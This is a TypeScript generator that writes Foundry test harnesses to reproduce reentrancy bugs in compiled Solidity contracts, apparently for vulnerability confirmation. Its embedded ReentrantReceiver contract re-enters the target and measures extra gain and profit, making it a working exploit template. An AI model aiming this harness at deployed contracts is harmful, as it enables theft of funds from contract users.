import { ACTORS, BLOCK_TIMESTAMP, CHEATCODE_ALLOW_2, FUNDING_WEI, REENTRY_DEPTH, TEMPLATES_2, type TemplateDef, type TemplateDef2 } from "./registry-2.js";
import { authorTest, checkAuthorInput, cheatcodesUsed, type AbiEntry, type Authored, type TemplateAuthorInput } from "./template-author.js";

/**
 * CANDIDATE template author 2 (B10). For the reentrancy class it writes the T-RE-CALLBACK@1 harness; for every other class it returns
 * the FROZEN author's output unchanged (template-author.ts `authorTest`, not edited). The same input contract as the frozen author:
 * `checkAuthorInput` (frozen) refuses any field other than anchor, cls and artefact, so a claim, rationale, span or line cannot be passed.
 *
 * The harness deploys the ORIGINAL creation bytecode compiled by the pinned solc (never recompiled by forge), as the frozen templates do,
 * and exposes each observation as a `test_<obs>_yes/_no` pair.
 */
export type Authored2 = { ok: true; template: TemplateDef | TemplateDef2; files: Array<{ path: string; content: string }>; matchTest: string; observations: string[]; facts_used: Record<string, unknown> }
  | { ok: false; code: "unsupported_by_model" | "no_template" | "input_invalid"; reason: string };

export const RE_TEMPLATE_ID = "T-RE-CALLBACK@1";
export const RE_OBSERVATIONS = ["deployed", "honestPaid", "noopGain", "mech", "reentered", "innerReverted", "extra", "profit"] as const;

const isPayable = (e: AbiEntry) => e.stateMutability === "payable" || e.payable === true;
const isView = (e: AbiEntry) => e.stateMutability === "view" || e.stateMutability === "pure" || e.constant === true;
const sig = (e: AbiEntry) => `${e.name}(${(e.inputs ?? []).map((i) => i.type).join(",")})`;
const SAFE_NAME = /^[A-Za-z_][A-Za-z0-9_]{0,100}$/;

export function templateFor2(cls: string): TemplateDef | TemplateDef2 | null { return Object.values(TEMPLATES_2).find((t) => t.classes.includes(cls)) ?? null; }

/** every `vm.<name>(` in a generated test must be on the candidate allow-list (the frozen list plus `warp`) */
export function cheatcodeViolations2(src: string): string[] { return cheatcodesUsed(src).filter((c) => !(CHEATCODE_ALLOW_2 as readonly string[]).includes(c)); }

/**
 * The argument policy (ARGUMENT_POLICY_2): the Solidity expression for one parameter, given the names of the caller (`who`) and the
 * call's credit amount (`amt`) in the helper; null when the policy does not cover the type.
 */
export function argumentFor2(type: string): string | null {
  if (type === "address") return "who";
  if (type === "bool") return "true";
  if (type === "uint256" || type === "uint") return "amt";
  const u = /^(u?int)(\d{0,3})$/.exec(type); if (u) return `${u[1]}${u[2] || "256"}(1)`;
  const b = /^bytes(\d{1,2})$/.exec(type); if (b && Number(b[1]) >= 1 && Number(b[1]) <= 32) return `bytes${b[1]}(hex"${"01".repeat(Number(b[1]))}")`;
  return null;
}
const encoder = (helper: string, e: AbiEntry, args: string[]) =>
  `    function ${helper}(address who, uint256 amt) internal pure returns (bytes memory) { who; amt; return abi.encodeWithSelector(bytes4(keccak256("${sig(e)}"))${args.length ? `, ${args.join(", ")}` : ""}); }\n`;

export function authorTest2(input: TemplateAuthorInput): Authored2 {
  const forbidden = checkAuthorInput(input as unknown as Record<string, unknown>); if (forbidden) return { ok: false, code: "input_invalid", reason: forbidden };
  const t = templateFor2(input.cls);
  if (!t) return { ok: false, code: "no_template", reason: `no template for class ${input.cls} in registry 2` };
  if (t.id !== RE_TEMPLATE_ID) return authorTest(input); // every frozen class: the frozen author, unchanged
  return authorReentrancy(t as TemplateDef2, input);
}

function authorReentrancy(t: TemplateDef2, input: TemplateAuthorInput): Authored2 {
  if (!/^[0-9a-f]+$/.test(input.artefact.bytecode) || input.artefact.bytecode.length < 2) return { ok: false, code: "input_invalid", reason: "the artefact has no creation bytecode (abstract contract, or a library or link reference)" };
  const abi = input.artefact.abi;
  const fns = abi.filter((e) => e.type === "function" && e.name && SAFE_NAME.test(e.name));
  const ctor = abi.find((e) => e.type === "constructor");
  if (ctor && (ctor.inputs ?? []).length) return { ok: false, code: "unsupported_by_model", reason: "the constructor takes parameters: the template cannot satisfy them without a protocol-specific setup" };
  const named = fns.filter((e) => e.name === input.anchor.function);
  if (!named.length) return { ok: false, code: "unsupported_by_model", reason: `the compiler ABI has no external function ${input.anchor.function} (internal, a fallback, or misnamed)` };
  if (named.length > 1) return { ok: false, code: "unsupported_by_model", reason: `${input.anchor.function} is overloaded: the anchor names no single signature` };
  const anchor = named[0]!;
  if (isView(anchor)) return { ok: false, code: "unsupported_by_model", reason: "the anchor is view or pure: it cannot move value" };
  const anchorArgs: string[] = [];
  for (const p of anchor.inputs ?? []) { const a = argumentFor2(p.type); if (a === null) return { ok: false, code: "unsupported_by_model", reason: `anchor parameter type ${p.type} is outside the argument policy` }; anchorArgs.push(a); }
  const count = new Map<string, number>(); for (const e of fns) count.set(e.name!, (count.get(e.name!) ?? 0) + 1);
  const credit: Array<{ e: AbiEntry; args: string[] }> = [];
  for (const e of fns) {
    if (e === anchor || !isPayable(e) || count.get(e.name!)! > 1) continue;
    const args = (e.inputs ?? []).map((p) => argumentFor2(p.type)); if (args.some((a) => a === null)) continue;
    credit.push({ e, args: args as string[] });
  }
  if (!credit.length) return { ok: false, code: "unsupported_by_model", reason: "no other payable function whose inputs the argument policy covers, to create a credit for the receiver" };
  const facts: Record<string, unknown> = { source: "compiler ABI of the sealed snapshot's file", compiler: input.artefact.compiler, anchor: sig(anchor), anchor_payable: isPayable(anchor),
    credit_functions: credit.map((c) => sig(c.e)), reentry_depth: REENTRY_DEPTH, block_timestamp: BLOCK_TIMESTAMP, bytecode_bytes: input.artefact.bytecode.length / 2 };
  const obs = [...RE_OBSERVATIONS];
  const name = `Repro_${t.id.replace(/[^A-Za-z0-9]/g, "_")}`;
  const helpers = encoder("_anchorFor", anchor, anchorArgs) + credit.map((c, i) => encoder(`_creditFor${i}`, c.e, c.args)).join("");
  const setup = credit.map((_, i) => `        IActor(who).act(t, _creditFor${i}(who, CREDIT), CREDIT); _call(HONEST, t, _creditFor${i}(HONEST, 2 ether), 2 ether);`).join("\n");
  const body = `// SPDX-License-Identifier: UNLICENSED
// CANDIDATE (registry 2, B10). GENERATED by template-reproducer@2-candidate from ${t.id}. Target: ${input.anchor.file}:${input.anchor.contract}.${input.anchor.function}
// The target is the ORIGINAL creation bytecode compiled by ${input.artefact.compiler} from the sealed snapshot; this harness never recompiles it.
pragma solidity 0.8.28;
import {Test} from "forge-std/Test.sol";

interface IActor { function act(address t, bytes calldata d, uint256 v) external returns (bool ok); }
contract AcceptingReceiver {
    receive() external payable {}
    fallback() external payable {}
    function act(address t, bytes calldata d, uint256 v) external returns (bool ok) { (ok, ) = t.call{value: v}(d); }
}
/// re-enters the armed target from receive/fallback, up to DEPTH times; a reverting re-entrant call is caught and counted
contract ReentrantReceiver {
    uint256 internal constant DEPTH = ${REENTRY_DEPTH};
    address internal target; bytes internal data;
    uint256 public depth; uint256 public completed; uint256 public reverted;
    function arm(address t, bytes calldata d) external { target = t; data = d; }
    function act(address t, bytes calldata d, uint256 v) external returns (bool ok) { (ok, ) = t.call{value: v}(d); }
    receive() external payable { _reenter(); }
    fallback() external payable { _reenter(); }
    function _reenter() internal {
        if (target == address(0) || depth >= DEPTH) return;
        depth += 1;
        (bool ok, ) = target.call(data);
        if (ok) completed += 1; else reverted += 1;
    }
}

contract ${name} is Test {
    bytes internal constant CODE = hex"${input.artefact.bytecode}";
    address internal constant DEPLOYER = address(uint160(${ACTORS.deployer}));
    address internal constant ATTACKER = address(uint160(${ACTORS.attacker}));
    address internal constant HONEST = address(uint160(${ACTORS.honest}));
    uint256 internal constant CREDIT = 1 ether;
    uint256 internal constant CREDITS = ${credit.length};
    uint256 internal constant DEPTH = ${REENTRY_DEPTH};
    function _fund() internal { vm.deal(DEPLOYER, ${FUNDING_WEI}); vm.deal(ATTACKER, ${FUNDING_WEI}); vm.deal(HONEST, ${FUNDING_WEI}); }
    function _deploy() internal returns (address t) {
        bytes memory c = CODE;
        vm.prank(DEPLOYER);
        assembly { t := create(0, add(c, 0x20), mload(c)) }
        if (t.code.length == 0) t = address(0);
    }
    function _call(address from, address t, bytes memory d, uint256 v) internal returns (bool ok) {
        if (from.balance < v) return false;
        vm.prank(from);
        (ok, ) = t.call{value: v}(d);
    }
    struct Obs { ${obs.map((o) => `bool ${o};`).join(" ")} }
${helpers}    function _credit(address t, address who) internal {
${setup}
    }
    function _gain(uint256 b, uint256 a) internal pure returns (uint256) { return a > b ? a - b : 0; }
    function _observe() internal returns (Obs memory o) {
        vm.warp(${BLOCK_TIMESTAMP});
        _fund();
        address t = _deploy(); if (t == address(0)) return o; o.deployed = true;
        uint256 s = vm.snapshotState();
        uint256 seqTotal;
        {   // C-HONEST: an accepting receiver with the same credit is paid by one anchor call; C-SEQ: DEPTH more sequential calls
            AcceptingReceiver a = new AcceptingReceiver(); vm.deal(address(a), 10 ether); _credit(t, address(a));
            uint256 b = address(a).balance;
            a.act(t, _anchorFor(address(a), CREDIT), 0); o.honestPaid = address(a).balance > b;
            for (uint256 i = 0; i < DEPTH; i++) a.act(t, _anchorFor(address(a), CREDIT), 0);
            seqTotal = _gain(b, address(a).balance);
        }
        vm.revertToState(s);
        ReentrantReceiver r = new ReentrantReceiver(); vm.deal(address(r), 10 ether); _credit(t, address(r));
        r.arm(t, _anchorFor(address(r), CREDIT));
        uint256 b0 = address(r).balance;
        { uint256 s2 = vm.snapshotState(); o.noopGain = address(r).balance > b0; vm.revertToState(s2); }  // C-NOOP: no anchor call
        o.mech = r.act(t, _anchorFor(address(r), CREDIT), 0);
        o.reentered = r.completed() > 0;
        o.innerReverted = r.reverted() > 0;
        uint256 got = _gain(b0, address(r).balance);
        o.extra = o.mech && o.reentered && got > seqTotal;
        o.profit = o.extra && got > CREDIT * CREDITS;
    }
${obs.map((o) => `    function test_${o}_yes() public { Obs memory x = _observe(); assertTrue(x.${o}); }
    function test_${o}_no() public { Obs memory x = _observe(); assertFalse(x.${o}); }`).join("\n")}
}
`;
  const bad = cheatcodeViolations2(body);
  if (bad.length) return { ok: false, code: "input_invalid", reason: `generated test uses cheatcodes outside the allow-list: ${bad.join(", ")}` };
  return { ok: true, template: t, files: [{ path: "test/Repro.t.sol", content: body }], matchTest: "test_", observations: obs, facts_used: { ...facts, cheatcodes: cheatcodesUsed(body) } };
}

/** the frozen Authored shape, for callers typed against template-author.ts */
export type { Authored };
